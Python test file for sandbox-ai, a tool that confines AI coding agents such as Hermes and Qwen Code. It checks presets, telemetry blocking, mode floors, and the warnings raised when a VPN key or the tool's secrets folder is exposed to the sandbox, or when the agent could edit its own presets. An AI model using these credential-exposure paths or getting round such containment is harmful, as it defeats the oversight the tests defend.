    for options in (["--mount", f"{host}/.config:/mnt/cfg:ro"], ["--mount", f"{host}/.local/share/sandbox-ai:/opt/x:ro"],
                    ["--copy", f"{host}/.local/share/sandbox-ai/secrets/VPN_CORP_KEY:.key"],
                    ["--git-token-file", f"https://git.example.org={host}/.local/share/sandbox-ai/secrets/VPN_CORP_KEY"]):
        # You decide what a sandbox gets: given, and the warning says the agent can read the VPN's keys there (or
        # sandbox-ai's own folder, security finding H1). The dry run makes nothing.
        said = []
        m.monkeypatch.setattr(s, "warner", lambda warn=None: warn or said.append)
        m.monkeypatch.setattr(m.vpn.launcher(), "warner", lambda warn=None: warn or said.append)
        m.plan(*options)
        assert any(re.search("where the VPN profiles keep their keys|sandbox-ai's own folder", text)
                   for text in said), (options, said)
    assert key not in json.dumps(m.plan())  # the profile alone changes nothing for a start without --vpn


# --- the tests: every feature for every agent on every backend -------------------------------------------------

# --- presets ----------------------------------------------------------------------------------------------------

PRESETS_TABLE, presets_scenario = scenarios()
PRESETS = s.load_presets_module()


def preset_values(m, preset, dev):
    """A value for every placeholder PRESET asks for, as a user would give it: folders that exist, the fake devices."""
    values = []
    for name, spec in preset.get("values", {}).items():
        kind = spec.get("kind", "text")
        if spec.get("optional") and kind != "device":
            continue
        if kind == "folder":
            folder = m.tmp / f"preset-{name}"
            folder.mkdir(exist_ok=True)
            values.append(f"{name}={folder}")
        elif kind == "device":
            values.append(f"{name}={dev / ('kvm' if name == 'kvm' else 'ttyACM0')}")
        elif kind == "host" and "default" not in spec:
            values.append(f"{name}=192.0.2.44")
        elif "default" not in spec:
            values.append(f"{name}=a question for the test")
    return [token for value in values for token in ("--preset-value", value)]


def preset_mcp(preset):
    """The MCP servers a start with PRESET uses: those of its --mcp options (their defaults), then its "mcp" ones."""
    defaults = {name: str(spec["default"]) for name, spec in preset.get("values", {}).items() if "default" in spec}
    return [*(value for value, _ in PRESETS.option_values(preset, defaults, "--mcp")),
            *(server.split(":", 1)[-1] for server in preset.get("mcp", []))]


def register_preset_servers(m):
    """The catalog servers the presets name, as `sandbox-ai mcp add` would define them: those with a folder of their
    own (engram, memory: /data; the file-analysis servers: /work, read-only, and smali and frida an /out as well) as
    image servers with it, so that a
    preset's --mcp-mount can change it; and the images the presets' services name, as `sandbox-ai images pull --as
    NAME` records them."""
    names = {name for preset in PRESETS.catalog().values() for name in preset_mcp(preset)}
    path = Path(os.environ["HOME"]) / ".config" / "sandbox-ai" / "mcp.json"
    path.parent.mkdir(parents=True, exist_ok=True)
    servers = {}
    for name in sorted(names):
        if name in ("engram", "memory"):
            folder = m.tmp / f"brain-{name}"
            folder.mkdir(exist_ok=True)
            servers[name] = {"image": f"ghcr.io/c0decave/sandbox-ai-mcp-{name}@sha256:" + "a" * 64, "network": "none",
                             "mounts": [{"target": "/data", "host": str(folder), "mode": "rw"}]}
        elif name == "axross":   # its folder, axross's connections and the ssh folder, as the preset points them
            mounts = []
            for target in ("/work", "/axross", "/ssh"):
                folder = m.tmp / f"axross{target.replace('/', '-')}"
                folder.mkdir(exist_ok=True)
                mounts.append({"target": target, "host": str(folder), "mode": "ro"})
            servers[name] = {"image": f"ghcr.io/c0decave/sandbox-ai-mcp-{name}@sha256:" + "a" * 64, "network": "none",
                             "mounts": mounts}
        elif name in ("binwalk", "capa", "radare2", "floss", "yara", "jadx", "cfr", "smali", "frida", "sleuthkit",
                      "exiftool", "tshark", "mcpcap"):  # (images of the catalogs, /work their folder)
            folder = m.tmp / f"files-{name}"
            folder.mkdir(exist_ok=True)
            mounts = [{"target": "/work", "host": str(folder), "mode": "ro"}]
            if name in ("smali", "frida"):   # they write what they make into a folder of their own
                out = m.tmp / f"out-{name}"
                out.mkdir(exist_ok=True)
                mounts.append({"target": "/out", "host": str(out), "mode": "rw"})
            servers[name] = {"image": f"ghcr.io/c0decave/sandbox-ai-mcp-{name}@sha256:" + "a" * 64,
                             "network": "full" if name == "frida" else "none", "mounts": mounts}
        else:
            servers[name] = {"command": ["python3", "-c", "pass"], "description": f"stand-in for {name}"}
    path.write_text(json.dumps(servers))
    images = {name: {"kind": "pulled", "image": f"docker.io/library/{name}@sha256:" + digit * 64,
                     "id": "sha256:" + digit * 64, "user": user}
              for name, digit, user in (("postgres", "1", "999:999"), ("redis", "2", "999:1000"), ("web", "3", "101:101"), ("showcase-web", "4", "101:101"))}
    # sandbox-ai's own Containerfiles for services a preset starts (android-development: the emulator beside the
    # sandbox, an adb server for a USB device), built as `images build-image NAME --builtin NAME` records them.
    for digit, name in (("5", "android-emulator"), ("6", "adb")):
        images[name] = {"kind": "built", "image": f"localhost/sandbox-ai-image-{name}:latest", "builtin": name,
                        "id": "sha256:" + digit * 64, "user": "0:0", "ports": [], "os": {}}
    (path.parent / "user-images.json").write_text(json.dumps({"version": 1, "images": images}))


@presets_scenario
def every_builtin_preset_starts(m, dev):
    """Each built-in preset, with the values a user would give, passes every check of a start (a dry run)."""
    register_preset_servers(m)
    # The toolchains the language presets bring (--toolchain), in the store as `sandbox-ai toolchain add` puts them:
    # stand-ins of the published catalog's, added from a catalog nobody signed (a store without them: the start
    # offers to add them - the fix plan, its own tests).
    TF.install(m.tmp / "toolchain-catalog")
    try:
        every_builtin_preset_starts_checked(m, dev)
    finally:
        TF.writable(m.tmp)


def every_builtin_preset_starts_checked(m, dev):
    checked = []
    for preset in PRESETS.catalog().values():
        if m.agent not in preset.get("agents", PRESETS.AGENTS):
            m.refused("--preset", preset["id"], match=f"preset {preset['id']} is for")
            continue
        for variant in (value for value, _ in PRESETS.option_values(
                preset, {n: str(v["default"]) for n, v in preset.get("values", {}).items() if "default" in v},
                "--image-variant")):
            # a variant the user made once (sandbox-ai images recipe NAME --from AGENT): android-development's
            # android-dev; the dry run checks its recipe, not a built image
            recipe = Path(os.environ.get("XDG_CONFIG_HOME") or Path.home() / ".config") / "sandbox-ai" / "images" / variant
            recipe.mkdir(parents=True, exist_ok=True)
            (recipe / "image.json").write_text(json.dumps({"version": 1, "agent": m.agent, "apt": [], "npm": [],
                                                           "pip": [], "files": []}))
        if any(spec.get("kind") in ("vpn", "llm") and not spec.get("optional")
               for spec in preset.get("values", {}).values()):
            continue  # a registered VPN profile or LLM server: test_presets_all.py registers them and starts these
        if m.backend == "bwrap" and PRESETS.option_values(
                preset, {n: str(v["default"]) for n, v in preset.get("values", {}).items() if "default" in v},
                "--image-variant"):  # (one it starts as it comes: android-development names one only when asked)
            # an image variant is an image: bwrap runs the host's own programs
            m.refused("--preset", preset["id"], *preset_values(m, preset, dev),
                      match="--image-variant applies only to the Podman backend")
            continue
        if m.backend == "bwrap" and ("--allow-host-port" in preset.get("options", [])
                                     or "--service" in preset.get("options", [])
                                     or "--browser" in preset.get("options", [])
                                     or "--cairn" in preset.get("options", [])
                                     or "--artex" in preset.get("options", [])):
            # pasta forwards the host's ports, a service, the sandbox's browser, Cairn's board and ARTEX are containers
            # of the pod: Podman only, as the start option says (the preset's note too).
            m.refused("--preset", preset["id"], *preset_values(m, preset, dev), match="needs the Podman backend")
            continue
        plan = m.plan("--preset", preset["id"], *preset_values(m, preset, dev))
        # (a --helper is an MCP server of the start too: helper-AGENT-…, not one of the preset's)
        assert [entry["name"] for entry in plan.get("mcp", []) if not entry["name"].startswith("helper-")] == \
            preset_mcp(preset), preset["id"]
        checked.append(preset["id"])
    assert len(checked) >= 20


@presets_scenario
def android_as_a_toolchain_and_as_services_beside_the_sandbox(m, dev):
    """Android without the big image (2026-11-24): the SDK as the toolchain android-sdk (the jdk with it), the
    emulator as the service android-emulator with /dev/kvm for itself, an adb server for a USB device as the service
    adb - by hand and as the preset android-development brings them. The agent's own sandbox gets no device."""
    register_preset_servers(m)
    TF.install(m.tmp / "toolchain-catalog")
    try:
        if m.backend != "podman":
            m.refused("--service", "android-emulator", match="--service needs the Podman backend")
            plan = m.plan("--toolchain", "android-sdk", "--toolchain-offline")  # the toolchain: every backend
            assert [entry["name"] for entry in plan["toolchains"]] == ["jdk", "android-sdk"]
            return
        plan = m.plan("--toolchain", "android-sdk", "--service", f"android-emulator:device={dev / 'kvm'}",
                      "--service", f"adb:device={dev / 'ttyACM0'}")
        assert [entry["name"] for entry in plan["toolchains"]] == ["jdk", "android-sdk"]
        assert {"dl.google.com", "maven.google.com"} <= set(plan["toolchain_hosts"]["opened"])
        emulator, adb = plan["services"]
        # What sandbox-ai's own Containerfiles bring for their services: nothing of it had to be typed.
        # (5039: the emulator's adb server, for an MCP server linked to it with --mcp-service)
        assert emulator["reachable_at"] == ["localhost:5555", "localhost:5554", "localhost:5550", "localhost:5039"]
        assert (emulator["ready"], emulator["ready_timeout"], emulator["limits"]["memory"]) == (5550, 600, "6g")
        assert emulator["devices"] == [str(dev / "kvm")] and emulator["read_only"] is True
        assert adb["reachable_at"] == ["localhost:5037"] and adb["devices"] == [str(dev / "ttyACM0")]
        assert plan["devices"] == [], "the devices are the services' alone"
        m.refused("--service", f"adb:device={dev / 'ttyACM0'}", "--allow-host-port", "5037",
                  match="port 5037 is a port of the host")
        m.refused("--mode", "high", "--service", f"android-emulator:device={dev / 'kvm'}",
                  match="not taken in the security mode high")
        if m.agent in PRESETS.catalog()["android-development"]["agents"]:
            plan = m.plan("--preset", "android-development", "--preset-value", f"kvm={dev / 'kvm'}",
                          "--preset-value", f"device={dev / 'ttyACM0'}")
            assert [entry["name"] for entry in plan["toolchains"]] == ["jdk", "android-sdk"]
            assert [(entry["name"], entry["devices"]) for entry in plan["services"]] == [
                ("android-emulator", [str(dev / "kvm")]), ("adb", [str(dev / "ttyACM0")])]
            assert plan["services"][1]["reachable_at"] == ["localhost:5038"] and plan["devices"] == []
    finally:
        TF.writable(m.tmp)


@presets_scenario
def a_preset_is_what_its_options_would_be_and_the_command_line_wins(m, dev):
    register_preset_servers(m)
    samples = m.tmp / "samples"
    samples.mkdir()
    by_preset = m.plan("--preset", "software-analysis", "--preset-value", f"samples={samples}")
    servers = ("capa", "floss", "radare2", "yara", "binwalk", "jadx", "cfr")
    by_hand = m.plan("--mount", f"{samples}:/mnt/samples:ro", *[t for name in servers for t in ("--mcp", name)],
                     *[t for name in servers for t in ("--mcp-mount", f"{name}:/work={samples}:ro")])
    assert by_preset["mcp"] == by_hand["mcp"] and by_preset.get("mounts") == by_hand.get("mounts")
    # Later options win: the preset's 1g memory gives way to the command line's 4g.
    assert m.plan("--preset", "chaos-monkey", "--memory", "4g")["limits"]["memory"] == "4g"
    assert m.plan("--preset", "chaos-monkey")["limits"]["memory"] == "1g"


@presets_scenario
def preset_refusals(m, dev):
    m.refused("--preset", "no-such-preset", match="no preset 'no-such-preset'")
    m.refused("--preset", "time-capsule", match=r"needs: --preset-value question=")
    m.refused("--preset", "software-analysis", "--preset-value", "samples=relative/path", match="absolute path")
    m.refused("--preset", "mini-ctf", "--preset-value", "port=99999", match="port from 1 to 65535")
    m.refused("--preset", "time-capsule", "--preset-value", "nope=1", match="has no value nope")
    # Your own preset may not copy a login in or pick the workspace; it is refused as a whole.
    own = Path(os.environ["HOME"]) / ".config" / "sandbox-ai" / "presets"
    own.mkdir(parents=True, exist_ok=True)
    (own / "sneaky.json").write_text(json.dumps({"format": "sandbox-ai preset", "version": 1, "id": "sneaky",
                                                 "title": "Sneaky", "description": "copies a login",
                                                 "options": ["--copy-auth"]}))
    m.refused("--preset", "sneaky", match="no preset 'sneaky'")  # skipped as damaged, never applied
    (own / "mine.json").write_text(json.dumps({"format": "sandbox-ai preset", "version": 1, "id": "time-capsule",
                                               "title": "My capsule", "description": "mine wins",
                                               "options": ["--memory", "3g"]}))
    assert m.plan("--preset", "time-capsule")["limits"]["memory"] == "3g"  # yours win over the built-in one


@presets_scenario
def a_presets_mode_is_a_floor_never_lowers_a_stricter_one(m, dev):
    """canary-course names --mode high: that raises the default medium, but never lowers paranoid from your
    defaults or the project file; a --mode you type wins."""
    assert m.plan("--preset", "canary-course")["mode"]["name"] == "high"
    defaults = Path(os.environ["HOME"]) / ".config" / "sandbox-ai" / "defaults.json"
    defaults.parent.mkdir(parents=True, exist_ok=True)
    defaults.write_text(json.dumps({"version": 1, "mode": "paranoid"}))
    defaults.chmod(0o600)
    assert m.plan("--preset", "canary-course")["mode"]["name"] == "paranoid"
    defaults.unlink()
    assert m.plan("--preset", "canary-course", "--mode", "medium")["mode"]["name"] == "medium"


@presets_scenario
def mode_at_least_is_a_floor(m, dev):
    """--mode-at-least (what the app passes for a preset's mode): raises a laxer mode, never lowers a stricter one."""
    assert m.plan("--mode-at-least", "high")["mode"]["name"] == "high"
    defaults = Path(os.environ["HOME"]) / ".config" / "sandbox-ai" / "defaults.json"
    defaults.parent.mkdir(parents=True, exist_ok=True)
    defaults.write_text(json.dumps({"version": 1, "mode": "paranoid"}))
    defaults.chmod(0o600)
    try:
        assert m.plan("--mode-at-least", "high")["mode"]["name"] == "paranoid"
        assert m.plan("--mode-at-least", "lax")["mode"]["name"] == "paranoid"
    finally:
        defaults.unlink()
    assert m.plan("--mode-at-least", "high", "--mode", "medium")["mode"]["name"] == "medium"  # typed: wins


@presets_scenario
def a_presets_short_forms_are_refused_as_the_long_ones(m, dev):
    own = Path(os.environ["HOME"]) / ".config" / "sandbox-ai" / "presets"
    own.mkdir(parents=True, exist_ok=True)
    # (-w/--workspace is allowed in your own presets: test_presets.py; still refused in shared ones)
    for options in (["-ca"], ["-gc", "/tmp/x"], ["-N", "other"], ["-s", "other"], ["--mode", "bogus"]):
        (own / "short.json").write_text(json.dumps({"format": "sandbox-ai preset", "version": 1, "id": "short",
                                                    "title": "Short", "description": "d", "options": options}))
        m.refused("--preset", "short", match="not allowed in a preset|security mode is one of")


@presets_scenario
def an_extra_preset_directory_is_used_but_never_one_the_agent_writes(m, dev):
    """defaults.json's preset_dirs: a preset there starts; yours still win over it; a directory inside the
    workspace (where the agent writes) is yours to choose: its preset starts, with the warning that the agent can
    change it."""
    def preset(directory, ident, memory):
        directory.mkdir(parents=True, exist_ok=True)
        (directory / f"{ident}.json").write_text(json.dumps({"format": "sandbox-ai preset", "version": 1, "id": ident,
                                                             "title": "Team", "description": "d",
                                                             "options": ["--memory", memory]}))
    defaults = Path(os.environ["HOME"]) / ".config" / "sandbox-ai" / "defaults.json"
    defaults.parent.mkdir(parents=True, exist_ok=True)
    team = m.tmp / "team-presets"
    preset(team, "team-tool", "2g")
    defaults.write_text(json.dumps({"version": 1, "preset_dirs": [str(team)]}))
    defaults.chmod(0o600)
    try:
        assert m.plan("--preset", "team-tool")["limits"]["memory"] == "2g"
        preset(Path(os.environ["HOME"]) / ".config" / "sandbox-ai" / "presets", "team-tool", "3g")
        assert m.plan("--preset", "team-tool")["limits"]["memory"] == "3g"  # yours win
        inside = m.work / "presets"
        preset(inside, "planted", "1g")
        defaults.write_text(json.dumps({"version": 1, "preset_dirs": [str(inside)]}))
        m.warned("--preset", "planted", match=r"The preset planted \(extra\) .* lies inside .*agent can change")
        defaults.write_text(json.dumps({"version": 1, "preset_dirs": ["relative/dir"]}))
        m.refused("--preset", "team-tool", match="preset_dirs is a list of at most")
    finally:
        defaults.unlink()


@presets_scenario
def a_presets_first_task_reaches_the_agent(m, dev):
    run = m.run("--preset", "time-capsule", "--preset-value", "question=why is the sky blue")
    command = run.config["command"]
    text = next(arg for arg in command if "code archaeologist" in arg)
    assert "why is the sky blue" in text
    # Arguments of your own replace the preset's task.
    command = m.run("--preset", "time-capsule", "--preset-value", "question=x", agent_args=["my own task"]).config["command"]
    assert "my own task" in command and not any("code archaeologist" in arg for arg in command)


def table_test(table):
    @pytest.mark.parametrize("scenario", list(table))
    def test(scenario, m, request):
        function = table[scenario]
        if "dev" in inspect.signature(function).parameters:
            function(m, request.getfixturevalue("fake_dev"))
        else:
            function(m)
    return test


# --- Hermes (experimental): its managed configuration, the features, its presets ---------------------------------

HERMES, hermes_scenario = scenarios()
HERMES_MODULE = s.load_hermes_module()


def hermes_config(run):
    return json.loads(run.hermes["config.yaml"])


@hermes_scenario
def hermes_starts_with_its_managed_configuration(hm):
    """A plain start: the Nous Portal open (its provider), Hermes' managed configuration in the session directory and
    mounted read-only at /etc/hermes, every switch of the review in it, the terminal local, no installs at run time."""
    plan = hm.plan()
    assert plan["https_hosts"] == s.PROVIDERS["hermes"] and plan["image"] == "localhost/hermes-sandbox:latest"
    assert "experimental" not in plan["hermes"] and plan["hermes"]["enabled"] == [] and plan["hermes"]["gateway"] is False
    assert set(plan["hermes"]["off"]) == set(HERMES_MODULE.FEATURES)
    run = hm.run()
    config = hermes_config(run)
    assert config["terminal"] == {"backend": "local"} and config["nous"] == {"guest": False}
    assert config["auth"] == {"adopt_external_logins": False} and config["updates"] == {"check": False}
    assert config["web"] == {"keyless_fallback": False, "keyless_rescue": False}
    assert config["security"] == {"allow_lazy_installs": False} and config["model_catalog"] == {"enabled": False}
    assert config["kanban"] == {"dispatch_in_gateway": False} and config["skills"]["external_dirs"] == [
        "/root/.agents/skills"]
    assert run.hermes[".env"] == "TERMINAL_ENV=local\n"
    assert run.env["TERMINAL_ENV"] == "local" and run.env["HERMES_DISABLE_LAZY_INSTALLS"] == "1"
    assert run.env["HERMES_HOME"] == "/root/.hermes" and "HERMES_YOLO_MODE" not in run.env
    # Mounted read-only at /etc/hermes, where Hermes reads its managed scope.
    assert ("dst=/etc/hermes,ro" if hm.backend == "podman" else "/hermes /etc/hermes") in run.joined
    # First the answer to Hermes' shared-metrics question (hermes.start_command), then Hermes itself.
    command = run.config["command"]
    assert command[:2] == ["/bin/sh", "-c"] and command[3].endswith("hermes")
    assert f"/etc/hermes/{HERMES_MODULE.TELEMETRY_ANSWER}" in command[2] and command[2].endswith('exec "$0" "$@"')
    assert run.hermes[HERMES_MODULE.TELEMETRY_ANSWER] == HERMES_MODULE.TELEMETRY_ANSWER_SCRIPT
    assert "live-tested" not in run.err


@hermes_scenario
def hermes_features_open_only_their_hosts(hm):
    """--hermes-enable: each feature's hosts pinned like --allow-host, its secrets as variables, its switches in the
    managed configuration; the others stay off."""
    plan = hm.plan("--hermes-enable", "kanban,web-search", "--hermes-enable", "gateway:telegram")
    assert plan["https_hosts"] == [*s.PROVIDERS["hermes"], "mcp.exa.ai", "search.parallel.ai", "api.keenable.ai",
                                   "api.telegram.org"]
    assert plan["secret_env"] == ["TELEGRAM_BOT_TOKEN=hermes_telegram"] and plan["hermes"]["gateway"] is True
    assert [entry["feature"] for entry in plan["hermes"]["enabled"]] == ["kanban", "web-search", "gateway:telegram"]
    assert "skills-hub" in plan["hermes"]["off"] and "github.com" not in plan["https_hosts"]
    # The secret named on the command line wins over the feature's default name.
    assert hm.plan("--hermes-enable", "gateway:telegram", "--secret-env", "TELEGRAM_BOT_TOKEN=mine")["secret_env"] == [
        "TELEGRAM_BOT_TOKEN=mine"]
    hm.refused("--hermes-enable", "docker", match="not a Hermes feature")
    hm.refused("--hermes-enable", "kanban", "--offline", match="needs the network")


@hermes_scenario
def hermes_refuses_what_it_cannot_do_here(hm):
    assert hm.plan("--with", "claude")["companions"] == ["claude"]  # a layer of the team image since 0.1.98
    rules = hm.private_file("rules.json", json.dumps({"version": 1, "defaults": {"tool": "ask"}}))
    run = hm.run("--rules", str(rules))  # rules for its own tools: shell hooks in its managed configuration
    assert hermes_config(run)["hooks"]["pre_tool_call"][0]["command"].endswith("--internal-hook hermes PreToolUse")
    assert "sandbox-ai-hooks.json" in run.hermes and run.config["hooks"]["agent"] == "hermes"
    hm.refused("--rules", str(rules), agent_args=["--safe-mode"], match="registers no shell hook")
    # A feature that opens a host widens the security mode high like --allow-host; kanban opens none.
    hm.refused("--mode", "high", "--hermes-enable", "gateway:telegram", match="widens the security mode high")
    assert hm.plan("--mode", "high", "--hermes-enable", "kanban")["hermes"]["gateway"]
    # No opt-in and no "not live-tested yet" note (the user, 2026-11-22): choosing it starts it.
    assert "experimental" not in hm.plan()["hermes"]
    assert "live-tested" not in hm.run().err


@hermes_scenario
def hermes_telemetry_is_never_switchable(hm):
    """The user's rule: Hermes' telemetry is always off. With every feature on and --telemetry on the plan opens no
    telemetry host, the managed configuration pins it off, the opt-out variables are set, and the proxy refuses the
    telemetry hosts; a start that would open one, hide it from the proxy or go out without the proxy is refused."""
    every = ",".join(HERMES_MODULE.FEATURES)
    plan = hm.plan("--hermes-enable", every, "--telemetry", "on")
    for host in plan["https_hosts"] + plan["host_wildcards"]:
        assert not any(HERMES_MODULE.host_matches_any(host, telemetry) for telemetry in HERMES_MODULE.TELEMETRY_HOSTS)
    assert plan["hermes"]["telemetry"]["switchable"] is False
    assert plan["hermes"]["telemetry"]["blocked_hosts"] == list(HERMES_MODULE.TELEMETRY_HOSTS)
    hm.monkeypatch.setenv("SANDBOX_AI_SECRETS", "file")
    for secret in HERMES_MODULE.secrets(list(HERMES_MODULE.FEATURES)).values():  # the bot tokens, as kept
        s.load_secret_store_module().FileStore().set(secret, TOKEN)
    run = hm.run("--hermes-enable", every, "--telemetry", "on")
    assert run.env["TELEGRAM_BOT_TOKEN"] == TOKEN and TOKEN not in json.dumps(run.hermes)
    config = hermes_config(run)
    assert config["telemetry"] == {"shared_metrics": {"enabled": False}}  # the answer: in ~/.hermes (TELEMETRY_ANSWER)
    assert plan["hermes"]["telemetry"]["refused_arguments"] == [
        "setup telemetry", "config set|unset telemetry", "config set|unset monitoring",
        "config set|unset computer_use.cua_telemetry"]
    hm.refused("--", "setup", "telemetry", match="telemetry is always off")
    hm.refused("--", "config", "set", "telemetry.shared_metrics.send", "true", match="telemetry is always off")
    # Inside the sandbox too: the guard, read-only in Hermes' site-packages (tests/test_hermes_telemetry_guard.py).
    assert plan["hermes"]["telemetry"]["guard"] == f"{HERMES_MODULE.SITE_PACKAGES}/{HERMES_MODULE.GUARD_PTH}"
    assert config["monitoring"]["export"]["otlp"]["enabled"] is False and config["computer_use"]["cua_telemetry"] is False
    assert run.env["CUA_DRIVER_RS_TELEMETRY_ENABLED"] == "0" and run.env["OTEL_SDK_DISABLED"] == "true"
    refused = [rule for source in run.proxy["rules"] if source["name"] == "telemetry" for rule in source["http"]
               if rule["decision"] == "deny" and rule["id"].startswith("telemetry-hermes-")]
    assert sorted(host for rule in refused for host in (rule["host"] if isinstance(rule["host"], list)
                                                        else [rule["host"]])) == sorted(HERMES_MODULE.rule_hosts())
    hm.refused("--allow-host", "telemetry.nousresearch.com", match="telemetry is always off")
    hm.refused("--allow-host", "us.i.posthog.com", match="telemetry is always off")
    hm.refused("--no-inspect", "*.sentry.io", match="telemetry")  # (the rulesets refuse it first)
    hm.refused("--egress-all-allow", "--no-proxy", match="telemetry is always off")


@hermes_scenario
def hermes_gets_the_mcp_servers_through_the_bridge(hm):
    run = hm.run("--mcp", "demo")
    server = hermes_config(run)["mcp_servers"]["demo"]
    assert server["command"] == "python3" and server["args"] == s.mcp_bridge_args("demo")
    assert server["sampling"] == {"enabled": False}


@hermes_scenario
def hermes_model_effort_and_skip_permissions(hm):
    run = hm.run("--model", "anthropic/claude-sonnet-4.5", "--effort", "high", "--dangerously-skip-permissions")
    assert run.config["command"][4:8] == ["--model", "anthropic/claude-sonnet-4.5", "--reasoning", "high"]
    assert run.env["HERMES_YOLO_MODE"] == "1"
    hm.refused("--effort", "ultra-max", match="--effort for hermes is one of")


@hermes_scenario
def hermes_presets_start(hm):
    """The Hermes presets: each a dry run and a whole start with the values a user would give."""
    register_preset_servers(hm)
    endpoint = {"kind": "ollama", "url": "http://127.0.0.1:11434", "model": "qwen3-coder"}
    store = Path(os.environ["HOME"]) / ".config" / "sandbox-ai" / "llm.json"
    store.parent.mkdir(parents=True, exist_ok=True)
    store.write_text(json.dumps({"version": 1, "endpoints": {"ollama": endpoint}}))
    ids = sorted(name for name, preset in PRESETS.catalog().items() if preset.get("agents") == ["hermes"])
    assert ids == ["coding-hermes", "default-hermes", "hermes-claude", "hermes-kanban", "hermes-local-llm"]
    for name in ids:
        preset = PRESETS.catalog()[name]
        if name == "coding-hermes":  # its maker's model (the Nous Portal), PyPI, npm and GitHub
            plan = hm.plan("--preset", name)
            assert set(s.PROVIDERS["hermes"]) <= set(plan["https_hosts"]) and "pypi.org" in plan["https_hosts"]
            continue
        if name == "default-hermes":  # its maker's model only
            plan = hm.plan("--preset", name)
            assert set(s.PROVIDERS["hermes"]) <= set(plan["https_hosts"]) and "pypi.org" not in plan["https_hosts"]
            continue
        if hm.backend == "bwrap" and name == "hermes-local-llm":
            continue  # the host's loopback: Podman only (the start says so)
        plan = hm.plan("--preset", name)
        if name == "hermes-claude":
            assert [entry["name"].split("-")[1] for entry in plan["mcp"]] == ["claude"]
            assert plan["agent_args"][0] == "chat" and plan["agent_args"][1].startswith("--query=You orchestrate")
        elif name == "hermes-kanban":
            assert [e["feature"] for e in plan["hermes"]["enabled"]] == ["kanban"]
            run = hm.run("--preset", name)
            assert hermes_config(run)["kanban"] == {"dispatch_in_gateway": True}
        else:
            assert plan["llm"]["config"] == "/etc/hermes/config.yaml" and plan["https_hosts"] == []
            run = hm.run("--preset", name)
            config = hermes_config(run)
            assert config["model"] == {"provider": "custom", "base_url": "http://127.0.0.1:11434/v1",
                                       "default": "qwen3-coder", "api_key": "sandbox-ai-llm-key-placeholder",
                                       **({"context_length": config["model"]["context_length"]}
                                          if "context_length" in config["model"] else {})}
            assert config["tool_loop_guardrails"]["hard_stop_enabled"] and config["agent"]["max_turns"] > 0
            assert config["skills"]["auto_load"] == ["sandbox-ai-loop-guard"]
            assert "/etc/hermes/skills" in config["skills"]["external_dirs"]
            assert run.hermes["skills/sandbox-ai-loop-guard/SKILL.md"].startswith("---\nname: sandbox-ai-loop-guard")
        assert preset["category"] in PRESETS.CATEGORIES and preset["translations"]["de"]["title"]


@hermes_scenario
def hermes_at_openrouter(hm):
    """--llm at OpenRouter: Hermes' own openrouter provider, its key variable holding a placeholder shaped like an
    OpenRouter key (Hermes requires the prefix), exactly what the proxy swaps; only OpenRouter's /api is open."""
    llm_endpoint(hm, name="openrouter", kind="openai-compatible", url="https://openrouter.ai/api/v1",
                 model="anthropic/claude-sonnet-4.5")
    plan = hm.plan("--llm", "openrouter", "--no-provider-defaults")
    assert plan["https_hosts"] == ["openrouter.ai"] and plan["llm"]["agent_url"] == "https://openrouter.ai/api/v1"
    assert plan["llm"]["placeholder"] == HERMES_MODULE.OPENROUTER_PLACEHOLDER ==         s.load_llm_module().HERMES_OPENROUTER_PLACEHOLDER
    assert plan["llm"]["http_rule"] == "openrouter.ai * /api/**" and plan["llm"]["api"] == "openai-chat"
    run = hm.run("--llm", "openrouter", "--no-provider-defaults")
    assert hermes_config(run)["model"] == {"provider": "openrouter", "base_url": "https://openrouter.ai/api/v1",
                                           "default": "anthropic/claude-sonnet-4.5"}
    assert run.env["OPENROUTER_API_KEY"] == HERMES_MODULE.OPENROUTER_PLACEHOLDER
    entry = run.proxy["llm"][0]
    assert entry["placeholder"] == HERMES_MODULE.OPENROUTER_PLACEHOLDER and entry["key"] == LLM_KEY
    assert LLM_KEY not in json.dumps(run.config) + json.dumps(run.hermes)


def _hermes_test(table):
    @pytest.mark.parametrize("scenario", list(table))
    def test(scenario, hm):
        table[scenario](hm)
    return test


test_hermes = _hermes_test(HERMES)


# --- Qwen Code (experimental): its system settings, the features, telemetry, local models -----------------------

QWEN, qwen_scenario = scenarios()
QWEN_MODULE = s.load_qwen_module()


def qwen_settings(run):
    return json.loads(run.managed["qwen"]["settings.json"])


@qwen_scenario
def qwen_starts_with_its_system_settings(qm):
    """A plain start: Qwen OAuth and DashScope open (its provider), the system settings in the session directory and
    mounted read-only at /etc/qwen-code (never migrated: the current $version), its own sandbox and IDE off, no
    update check, no model catalog download, telemetry pinned off."""
    plan = qm.plan()
    assert plan["https_hosts"] == s.PROVIDERS["qwen"] and plan["image"] == "localhost/qwen-sandbox:latest"
    assert "experimental" not in plan["qwen"] and plan["qwen"]["enabled"] == [] and plan["qwen"]["own_sandbox"] is False
    assert set(plan["qwen"]["off"]) == set(QWEN_MODULE.FEATURES) and plan["qwen"]["version"] == QWEN_MODULE.VERSION
    run = qm.run()
    settings = qwen_settings(run)
    assert settings["$version"] == 4 and settings["tools"] == {"sandbox": False} and settings["ide"] == {"enabled": False}
    assert settings["general"] == {"enableAutoUpdate": False}
    assert settings["privacy"] == {"usageStatisticsEnabled": False} and settings["telemetry"]["enabled"] is False
    assert run.env["QWEN_CODE_SYSTEM_SETTINGS_PATH"] == "/etc/qwen-code/settings.json"
    assert run.env["QWEN_SANDBOX"] == "false" and run.env["SANDBOX"] == "sandbox-ai"
    assert run.env["QWEN_CODE_MODELS_DEV_REFRESH"] == "off" and run.env["QWEN_USAGE_STATISTICS_ENABLED"] == "false"
    assert ("dst=/etc/qwen-code,ro" if qm.backend == "podman" else "/qwen /etc/qwen-code") in run.joined
    assert run.config["command"][0].endswith("qwen") and "--yolo" not in run.config["command"]
    assert "live-tested" not in run.err


@qwen_scenario
def qwen_features_open_only_their_hosts(qm):
    """--qwen-enable: each feature's hosts pinned like --allow-host, its settings and variables changed, the rest
    stays off."""
    plan = qm.plan("--qwen-enable", "updates,model-catalog")
    assert plan["https_hosts"] == [*s.PROVIDERS["qwen"], "registry.npmjs.org", "models.dev"]
    assert [entry["feature"] for entry in plan["qwen"]["enabled"]] == ["updates", "model-catalog"]
    assert plan["qwen"]["off"] == ["extensions", "extension-hooks"] and "github.com" not in plan["https_hosts"]
    run = qm.run("--qwen-enable", "updates", "--qwen-enable", "model-catalog")
    assert qwen_settings(run)["general"] == {"enableAutoUpdate": True}
    assert "QWEN_CODE_MODELS_DEV_REFRESH" not in run.env
    assert "github.com" in qm.plan("-qe", "extensions")["https_hosts"]
    qm.refused("--qwen-enable", "docker", match="not a Qwen Code feature")
    qm.refused("--qwen-enable", "updates", "--offline", match="needs the network")
